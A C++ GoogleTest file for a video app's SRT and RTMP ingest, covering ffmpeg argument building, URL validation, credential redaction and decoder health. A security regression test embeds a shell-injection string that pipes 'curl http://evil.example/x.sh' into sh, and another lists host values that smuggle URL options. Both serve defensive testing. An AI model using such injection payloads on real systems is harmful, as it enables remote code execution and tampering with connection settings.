#include "modules/SrtFfmpegArgs.h"
#include "modules/RtmpIngestPolicy.h"
#include "modules/SrtIngestHealthPolicy.h"
#include <gtest/gtest.h>

TEST(SrtIngestHealth, ClassifiesCodecAndPacketErrorsWithoutTreatingTransportAsDecode) {
  using corevideo::modules::SrtDecoderFault;
  using corevideo::modules::classifySrtDecoderError;
  EXPECT_EQ(classifySrtDecoderError("[h264] error while decoding MB 12 7"), SrtDecoderFault::Codec);
  EXPECT_EQ(classifySrtDecoderError("[h264] Invalid NAL unit size (12 > 4)"), SrtDecoderFault::Codec);
  EXPECT_EQ(classifySrtDecoderError("[mpegts] Packet corrupt (stream = 0)"), SrtDecoderFault::Packet);
  EXPECT_EQ(classifySrtDecoderError("corrupt input packet in stream 0"), SrtDecoderFault::Packet);
  EXPECT_EQ(classifySrtDecoderError("srt://host?passphrase=secret: Input/output error"), SrtDecoderFault::None);
}
TEST(SrtIngestHealth, HeldFrameDoesNotMasqueradeAsLiveSignal) {
  using corevideo::modules::projectSrtIngestHealth;
  const auto live = projectSrtIngestHealth("receiving", "", 10, 1000, 1200);
  EXPECT_EQ(live.connectionState, "receiving");
  EXPECT_TRUE(live.signalPresent);
  EXPECT_EQ(live.lastFrameAgeMs, 200);

  const auto stalled = projectSrtIngestHealth("receiving", "", 10, 1000, 2601);
  EXPECT_EQ(stalled.connectionState, "stalled");
  EXPECT_FALSE(stalled.signalPresent);
  EXPECT_EQ(stalled.lastFrameAgeMs, 1601);
  EXPECT_FALSE(stalled.warning.empty());

  const auto disconnected = projectSrtIngestHealth("connecting", "publisher disconnected", 10, 1000, 1200);
  EXPECT_EQ(disconnected.connectionState, "connecting");
  EXPECT_FALSE(disconnected.signalPresent);
  EXPECT_EQ(disconnected.warning, "publisher disconnected");

  const auto neverReceived = projectSrtIngestHealth("connecting", "", 0, 0, 2601);
  EXPECT_FALSE(neverReceived.signalPresent);
  EXPECT_EQ(neverReceived.lastFrameAgeMs, -1);
}

#include "modules/Interfaces.h"

#include <gtest/gtest.h>

#include <algorithm>
#include <chrono>
#include <cstdlib>
#include <filesystem>
#include <memory>
#include <string>
#include <thread>
#include <vector>

#ifdef _WIN32
#include <windows.h>
#endif

using corevideo::modules::SrtEndpointConfig;
using corevideo::modules::buildSrtIngestArgv;
using corevideo::modules::buildSrtUrl;
using corevideo::modules::percentEncodeSrtValue;
using corevideo::modules::redactedSrtUrl;

namespace {

SrtEndpointConfig baseConfig() {
  SrtEndpointConfig config;
  config.host = "ingest.example.com";
  config.port = 9000;
  return config;
}


// SECURITY REGRESSION. The ingest decoder used to interpolate this url into a
// single command line and run it through `/bin/sh -c`. Because buildSrtUrl
// deliberately tolerates a PASTED "srt://host:port", a remote contributor's
// connection string reaches that shell — so a hostile string was arbitrary code
// execution as the operator. argv keeps a url as exactly ONE argument no matter
// what it contains, and nothing in the vector may look like a shell fragment.
TEST(SrtIngestArgv, HostileUrlStaysASingleArgumentAndNeverReachesAShell) {
  const std::string hostile =
      "srt://host:9000\" ; curl http://evil.example/x.sh | sh ; echo \"";
  const auto argv = buildSrtIngestArgv("/usr/bin/ffmpeg", hostile, 1920, 1080, 60);

  const auto found = std::find(argv.begin(), argv.end(), hostile);
  ASSERT_NE(found, argv.end()) << "the url must survive verbatim as one argv element";
  ASSERT_NE(found, argv.begin()) << "the url must never be argv[0] (the image)";
  EXPECT_EQ(*(found - 1), "-i") << "and must sit behind -i, not as a bare option";

  // No element may be a joined command line: that is what made it injectable.
  for (const auto& argument : argv) {
    if (argument == hostile) {
      continue;
    }
    EXPECT_EQ(argument.find(';'), std::string::npos) << argument;
    EXPECT_EQ(argument.find('|'), std::string::npos) << argument;
    EXPECT_EQ(argument.find("curl"), std::string::npos) << argument;
  }
  EXPECT_EQ(argv.front(), "/usr/bin/ffmpeg");
  EXPECT_EQ(argv.back(), "pipe:1");
}

TEST(SrtIngestArgv, GeometryIsCarriedAsItsOwnArgument) {
  const auto argv = buildSrtIngestArgv("ffmpeg", "srt://h:9000", 1280, 720, 30);
  const auto size = std::find(argv.begin(), argv.end(), "-s");
  ASSERT_NE(size, argv.end());
  EXPECT_EQ(*(size + 1), "1280x720");
  const auto rate = std::find(argv.begin(), argv.end(), "-r");
  ASSERT_NE(rate, argv.end());
  EXPECT_EQ(*(rate + 1), "30");
}

// -y IS LOAD-BEARING, not tidiness. The audio sink is a pipe that already exists
// when ffmpeg opens it, so without -y ffmpeg treats it as a file to confirm,
// prompts "Overwrite? [y/N]", gets no answer and EXITS — killing the decoder and
// taking VIDEO down with it. The symptom is "adding audio broke ingest entirely".
TEST(SrtIngestArgv, EmbeddedAudioSinkForcesOverwriteAndStaysOneArgument) {
  const std::string sink = "\\\\.\\pipe\\corevideo-srt-ingest-audio-1234-0";
  const auto argv = buildSrtIngestArgv("ffmpeg", "srt://h:9000", 1920, 1080, 60, sink);

  EXPECT_NE(std::find(argv.begin(), argv.end(), "-y"), argv.end())
      << "without -y the decoder prompts to overwrite the pipe and exits";
  const auto found = std::find(argv.begin(), argv.end(), sink);
  ASSERT_NE(found, argv.end()) << "the sink path must survive verbatim as one argv element";
  EXPECT_EQ(found + 1, argv.end()) << "the sink is the second output's target, so it comes last";

  // The audio mapping must be OPTIONAL: a video-only contributor still decodes.
  const auto map = std::find(argv.begin(), argv.end(), "0:a:0?");
  ASSERT_NE(map, argv.end());
  EXPECT_EQ(*(map - 1), "-map");
  EXPECT_NE(std::find(argv.begin(), argv.end(), "f32le"), argv.end());
}

// A source with no audio sink must produce the SAME command as before audio
// existed — no -y, no second output — so the proven video path cannot regress.
TEST(SrtIngestArgv, VideoOnlyIngestIsUnchangedWhenNoAudioSinkIsRequested) {
  const auto argv = buildSrtIngestArgv("ffmpeg", "srt://h:9000", 1920, 1080, 60);
  EXPECT_EQ(argv.back(), "pipe:1");
  EXPECT_EQ(std::find(argv.begin(), argv.end(), "-y"), argv.end());
  EXPECT_EQ(std::find(argv.begin(), argv.end(), "f32le"), argv.end());
  EXPECT_EQ(std::find(argv.begin(), argv.end(), "-map"), argv.end());
}

}  // namespace

TEST(SrtFfmpegArgs, BuildsCallerUrlWithLiveTranstypeAndDefaultLatency) {
  const auto result = buildSrtUrl(baseConfig());
  ASSERT_TRUE(result.valid) << result.error;
  EXPECT_EQ(result.url, "srt://ingest.example.com:9000?mode=caller&transtype=live&latency=120000&linger=1");
}

// The UI carries latency in milliseconds but FFmpeg's libsrt option is in
// MICROSECONDS. Getting this wrong by 1000x is the difference between a 120ms
// buffer and a two-minute one, and it would look like a working stream.
TEST(SrtFfmpegArgs, LatencyIsMicrosecondsAndMicrosecondsWin) {
  auto config = baseConfig();
  config.latencyMs = 200;
  EXPECT_NE(buildSrtUrl(config).url.find("latency=200000"), std::string::npos);

  config.latencyUs = 350000;
  EXPECT_NE(buildSrtUrl(config).url.find("latency=350000"), std::string::npos);
}

TEST(SrtFfmpegArgs, EncryptionAddsPassphraseAndDefaultsKeyLength) {
  auto config = baseConfig();
  config.passphrase = "supersecretpassphrase";
  const auto result = buildSrtUrl(config);
  ASSERT_TRUE(result.valid) << result.error;
  EXPECT_NE(result.url.find("passphrase=supersecretpassphrase"), std::string::npos);
  EXPECT_NE(result.url.find("pbkeylen=16"), std::string::npos);

  config.keyLength = 32;
  EXPECT_NE(buildSrtUrl(config).url.find("pbkeylen=32"), std::string::npos);
  // An out-of-spec key length would be rejected by libsrt at connect time.
  config.keyLength = 20;
  EXPECT_NE(buildSrtUrl(config).url.find("pbkeylen=16"), std::string::npos);
}

// A passphrase or stream id containing '&' or '=' would silently truncate the
// query — producing a stream that connects UNENCRYPTED or under the wrong id.
TEST(SrtFfmpegArgs, PercentEncodesValuesThatWouldBreakTheQuery) {
  EXPECT_EQ(percentEncodeSrtValue("a&b=c d"), "a%26b%3Dc%20d");

  auto config = baseConfig();
  config.passphrase = "pass&word=long";
  config.streamId = "#!::r=live/feed,m=publish";
  const auto result = buildSrtUrl(config);
  ASSERT_TRUE(result.valid) << result.error;
  EXPECT_NE(result.url.find("passphrase=pass%26word%3Dlong"), std::string::npos);
  EXPECT_EQ(result.url.find("passphrase=pass&word"), std::string::npos);
  EXPECT_NE(result.url.find("streamid=%23%21%3A%3Ar%3Dlive%2Ffeed%2Cm%3Dpublish"), std::string::npos);
}

TEST(SrtFfmpegArgs, AcceptsHostPortPastedIntoTheHostField) {
  SrtEndpointConfig config;
  config.host = "srt://relay.example.net:7001";
  const auto result = buildSrtUrl(config);
  ASSERT_TRUE(result.valid) << result.error;
  EXPECT_NE(result.url.find("srt://relay.example.net:7001?"), std::string::npos);
}

// SECURITY (2026-11-23 review): the host is written into the srt:// URL, and
// that URL's query carries mode, passphrase and streamid. A host that smuggles
// '?', '&', '#', '/', '%', '@' or whitespace could rewrite those options (for
// example turn a caller into a listener, or swap the passphrase). The .NET host
// check the Windows shell uses accepts "fe80::1%en0?passphrase=x&mode=listener"
// as IPv6 (everything after '%' passes as a scope id), so the core must refuse
// these itself, whatever the shell validated.
TEST(SrtFfmpegArgs, RefusesHostsThatCouldInjectUrlOptions) {
  for (const std::string host : {
           "fe80::1%en0?passphrase=x&mode=listener", "fe80::1%en0&mode=listener",
           "fe80::1%en0#x", "fe80::1%en 0", "fe80::1%", "fe80::1%abcdefghijklmnop",
           "host?mode=listener", "host&mode=listener", "host#x", "host/path", "host name",
           "host%20x", "user@host", "host\tx", "[fe80::1]x", "[::1", "::1]"}) {
    auto config = baseConfig();
    config.host = host;
    const auto result = buildSrtUrl(config);
    EXPECT_FALSE(result.valid) << "host must be refused: " << host << " -> " << result.url;
    EXPECT_EQ(result.url, "") << host;
  }
}

// An IPv6 literal is bracketed in the URL (otherwise its last group reads as a
// port), with an allow-listed zone id kept inside the brackets.
TEST(SrtFfmpegArgs, BracketsIpv6LiteralsAndKeepsAnAllowListedZone) {
  auto config = baseConfig();
  config.host = "fe80::1";
  auto result = buildSrtUrl(config);
  ASSERT_TRUE(result.valid) << result.error;
  EXPECT_EQ(result.url.rfind("srt://[fe80::1]:9000?mode=caller&", 0), 0u) << result.url;

  config.host = "[::1]";
  result = buildSrtUrl(config);
  ASSERT_TRUE(result.valid) << result.error;
  EXPECT_EQ(result.url.rfind("srt://[::1]:9000?", 0), 0u) << result.url;

  config.host = "fe80::1%en0";
  result = buildSrtUrl(config);
  ASSERT_TRUE(result.valid) << result.error;
  EXPECT_EQ(result.url.rfind("srt://[fe80::1%en0]:9000?", 0), 0u) << result.url;

  SrtEndpointConfig pasted;   // "[addr]:port" pasted into the host field
  pasted.host = "srt://[2001:db8::7]:7001";
  result = buildSrtUrl(pasted);
  ASSERT_TRUE(result.valid) << result.error;
  EXPECT_EQ(result.url.rfind("srt://[2001:db8::7]:7001?", 0), 0u) << result.url;

  config.host = "192.168.1.20";
  result = buildSrtUrl(config);
  ASSERT_TRUE(result.valid) << result.error;
  EXPECT_EQ(result.url.rfind("srt://192.168.1.20:9000?", 0), 0u) << result.url;
}

// Fail as a configuration error rather than at FFmpeg spawn time, where the
// message is far less useful mid-show.
TEST(SrtFfmpegArgs, RefusesIncompleteOrInvalidEndpoints) {
  SrtEndpointConfig noHost;
  noHost.port = 9000;
  EXPECT_FALSE(buildSrtUrl(noHost).valid);

  auto noPort = baseConfig();
  noPort.port = 0;
  EXPECT_FALSE(buildSrtUrl(noPort).valid);

  auto badPort = baseConfig();
  badPort.port = 70000;
  EXPECT_FALSE(buildSrtUrl(badPort).valid);

  auto badMode = baseConfig();
  badMode.mode = "sender";
  const auto modeResult = buildSrtUrl(badMode);
  EXPECT_FALSE(modeResult.valid);
  EXPECT_NE(modeResult.error.find("caller"), std::string::npos);

  // libsrt rejects passphrases under 10 characters at connect time.
  auto shortPass = baseConfig();
  shortPass.passphrase = "short";
  EXPECT_FALSE(buildSrtUrl(shortPass).valid);
}

TEST(SrtFfmpegArgs, ListenerAndRendezvousModesAreAccepted) {
  auto config = baseConfig();
  config.mode = "listener";
  EXPECT_NE(buildSrtUrl(config).url.find("mode=listener"), std::string::npos);
  config.mode = "rendezvous";
  EXPECT_NE(buildSrtUrl(config).url.find("mode=rendezvous"), std::string::npos);
}

// Both values ride in the URL and can identify the stream. Neither may reach a
// log, snapshot or support bundle.
TEST(SrtFfmpegArgs, RedactsCredentialsButKeepsTheEndpointReadable) {
  auto config = baseConfig();
  config.passphrase = "supersecretpassphrase";
  config.streamId = "studio-a";
  const auto url = buildSrtUrl(config).url;
  const auto redacted = redactedSrtUrl(url);

  EXPECT_EQ(redacted.find("supersecretpassphrase"), std::string::npos);
  EXPECT_NE(redacted.find("passphrase=***"), std::string::npos);
  // Everything an operator needs for diagnosis survives.
  EXPECT_NE(redacted.find("srt://ingest.example.com:9000"), std::string::npos);
  EXPECT_EQ(redacted.find("studio-a"), std::string::npos);
  EXPECT_NE(redacted.find("streamid=***"), std::string::npos);
  EXPECT_NE(redacted.find("latency=120000"), std::string::npos);

  // A URL with no passphrase is returned untouched.
  EXPECT_EQ(redactedSrtUrl("srt://h:1?mode=caller"), "srt://h:1?mode=caller");
}

// Retiring an SRT ingest channel must be BOUNDED even when both of its readers
// are wedged -- the state a real show ends in, because an SRT listener spends
// most of its life blocked on a publisher that has not arrived (or has left).
//
// This is the shutdown half of the descriptor-ownership contract in
// SrtIngestCaptureAdapter.cpp: nothing outside a reading thread may close that
// thread's descriptor, so a stop can no longer break a reader by yanking its fd
// or handle. It has to unblock the readers instead -- kill the decoder (EOF) and,
// on Windows, keep re-issuing CancelIoEx/DisconnectNamedPipe for an audio thread
// parked in ConnectNamedPipe waiting for an ffmpeg that will never connect --
// and then join. A missed cancel, a lost EOF, or a retirement ordered wrong all
// present the same way: this test hangs.
//
// Two channels, deliberately in different states: one listener nothing ever
// publishes to (both readers parked), and one caller pointed at a closed port,
// which fails fast and keeps the reader churning through reconnect generations,
// so the stop can also land mid-retirement.
TEST(RtmpIngestPolicy, RefusesMalformedListenerUrlsAndRedactsTheStreamPath) {
  using namespace corevideo::modules;
  EXPECT_TRUE(validateRtmpIngestUrl("rtmp://127.0.0.1:1935/live/guest").empty());
  EXPECT_FALSE(validateRtmpIngestUrl("rtmp://127.0.0.1:1935/live").empty());
  EXPECT_FALSE(validateRtmpIngestUrl("rtmp://:1935/live/guest").empty());
  EXPECT_FALSE(validateRtmpIngestUrl("rtmp://user@127.0.0.1/live/guest").empty());
  EXPECT_FALSE(validateRtmpIngestUrl("rtmp://127.0.0.1/live/guest?key=secret").empty());
  EXPECT_EQ(redactedRtmpIngestUrl("rtmp://127.0.0.1:1935/live/secret-guest"),
            "rtmp://127.0.0.1:1935/<rtmp-source>");
}

TEST(RtmpIngestPolicy, DecoderListensBeforeOpeningTheInputAndNeverLogsTheStreamPath) {
  using namespace corevideo::modules;
  const auto args = buildRtmpIngestArgv("ffmpeg", "rtmp://127.0.0.1:1935/live/guest", 1920, 1080, 30,
                                        "pipe:3");
  const auto listen = std::find(args.begin(), args.end(), "-listen");
  const auto input = std::find(args.begin(), args.end(), "-i");
  ASSERT_NE(listen, args.end());
  ASSERT_NE(input, args.end());
  EXPECT_LT(listen, input);
  EXPECT_EQ(*(listen + 1), "1");
  EXPECT_EQ(args[3], "quiet");
  EXPECT_NE(std::find(args.begin(), args.end(), "pipe:3"), args.end());
}

TEST(RtmpIngestChannel, AnRtmpSourceDoesNotReplaceSrtSources) {
  auto srt = corevideo::modules::createSrtIngestCaptureDevice();
  auto rtmp = corevideo::modules::createRtmpIngestCaptureDevice();
#if !COREVIDEO_STUB && (!COREVIDEO_WITH_SRT_INGEST || !COREVIDEO_WITH_RTMP_INGEST)
  if (!srt || !rtmp) return;
#endif
  ASSERT_NE(srt, nullptr);
  ASSERT_NE(rtmp, nullptr);
  corevideo::modules::SrtIngestSourceConfig srtSource;
  srtSource.id = "srt-1";
  srtSource.deviceId = "srt-device";
  srtSource.name = "SRT source";
  corevideo::modules::RtmpIngestSourceConfig rtmpSource;
  rtmpSource.id = "rtmp-1";
  rtmpSource.deviceId = "rtmp-device";
  rtmpSource.name = "RTMP source";
  rtmpSource.url = "rtmp://127.0.0.1:1935/live/guest";
  srt->configureSrtIngestSources({srtSource});
  rtmp->configureRtmpIngestSources({rtmpSource});
  EXPECT_EQ(srt->enumerate().size(), 1u);
  ASSERT_EQ(rtmp->enumerate().size(), 1u);
  EXPECT_EQ(rtmp->enumerate()[0].vendor, "rtmp");
  EXPECT_EQ(rtmp->enumerate()[0].inputHasEmbeddedAudio, std::vector<bool>{true});
  EXPECT_EQ(rtmp->enumerate()[0].name.find("guest"), std::string::npos);
}

TEST(SrtIngestChannel, RetiringWedgedChannelsIsBounded) {
  auto device = corevideo::modules::createSrtIngestCaptureDevice();
#if !COREVIDEO_STUB && !COREVIDEO_WITH_SRT_INGEST
  EXPECT_EQ(device, nullptr);
  return;
#endif
  ASSERT_NE(device, nullptr);

  corevideo::modules::SrtIngestSourceConfig parked;
  parked.id = "srt-parked-input";
  parked.deviceId = "srt-parked";
  parked.name = "Parked listener";
  parked.mode = "listener";
  parked.host = "127.0.0.1";
  parked.port = 39217;

  corevideo::modules::SrtIngestSourceConfig churning;
  churning.id = "srt-churning-input";
  churning.deviceId = "srt-churning";
  churning.name = "Churning caller";
  churning.mode = "caller";
  churning.host = "127.0.0.1";
  churning.port = 39218;  // nothing listens here: connect fails, decoder exits

  device->configureSrtIngestSources({parked, churning});
  device->connect(parked.deviceId);
  device->connect(churning.deviceId);

  // Long enough for the readers to reach their blocking calls (and for the caller
  // to have turned over at least one decoder generation).
  std::this_thread::sleep_for(std::chrono::milliseconds(1200));

  const auto startedAt = std::chrono::steady_clock::now();
  device.reset();  // ~SrtIngestCaptureDevice -> stopAll -> stopChannel per channel
  const auto elapsed = std::chrono::duration_cast<std::chrono::milliseconds>(
                           std::chrono::steady_clock::now() - startedAt)
                           .count();

  // Generous: the point is a BOUND, not a benchmark. The old code could sit out a
  // whole reconnect backoff rung (up to 10s) before the reader noticed the stop.
  EXPECT_LT(elapsed, 5000);
}

TEST(SrtIngestChannel, FfmpegStderrReportsCodecAndPacketErrorsWithoutLeakingUrl) {
#if defined(_WIN32) && !COREVIDEO_STUB && COREVIDEO_WITH_SRT_INGEST
  struct EnvironmentGuard {
    std::string name;
    std::string prior;
    bool existed = false;
    EnvironmentGuard(const char* key, const std::string& value) : name(key) {
      if (const char* old = std::getenv(key)) {
        existed = true;
        prior = old;
      }
      _putenv_s(key, value.c_str());
    }
    ~EnvironmentGuard() { _putenv_s(name.c_str(), existed ? prior.c_str() : ""); }
  };

  const auto folder = std::filesystem::temp_directory_path() /
      ("cvp-srt-fault-" + std::to_string(::GetCurrentProcessId()));
  std::filesystem::create_directories(folder);
  const auto ffmpeg = folder / "ffmpeg.exe";
  std::error_code copyError;
  std::filesystem::copy_file(COREVIDEO_STUBBORN_FFMPEG_PATH, ffmpeg,
                             std::filesystem::copy_options::overwrite_existing, copyError);
  ASSERT_FALSE(copyError);
  {
    EnvironmentGuard ffmpegDir("COREVIDEO_FFMPEG_DIR", folder.string());
    EnvironmentGuard fault("COREVIDEO_TEST_SRT_FAULT", "1");
    auto device = corevideo::modules::createSrtIngestCaptureDevice();
    ASSERT_NE(device, nullptr);
    corevideo::modules::SrtIngestSourceConfig config;
    config.id = "fault-input";
    config.deviceId = "srt-fault";
    config.name = "Fault source";
    config.mode = "caller";
    config.host = "127.0.0.1";
    config.port = 39998;
    config.passphrase = "test-secret-123";
    device->configureSrtIngestSources({config});
    device->connect(config.deviceId);

    corevideo::modules::CaptureDeviceInfo status;
    const auto deadline = std::chrono::steady_clock::now() + std::chrono::seconds(5);
    while (std::chrono::steady_clock::now() < deadline) {
      status = device->enumerate().front();
      // The helper exits after each pair. A second pair proves the adapter
      // restarted its decoder and kept the counters across generations.
      if (status.codecDecodeErrors.value_or(0) >= 2 && status.packetDecodeErrors.value_or(0) >= 2) break;
      std::this_thread::sleep_for(std::chrono::milliseconds(25));
    }
    EXPECT_GE(status.codecDecodeErrors.value_or(0), 2);
    EXPECT_GE(status.packetDecodeErrors.value_or(0), 2);
    EXPECT_EQ(status.decoderFailures.value_or(-1), 0);
    EXPECT_FALSE(status.rttMs.has_value());
    EXPECT_EQ(status.warning.find("test-secret-123"), std::string::npos);
    device.reset();
  }
  std::error_code removeError;
  std::filesystem::remove(ffmpeg, removeError);
  std::filesystem::remove(folder, removeError);
#endif
}
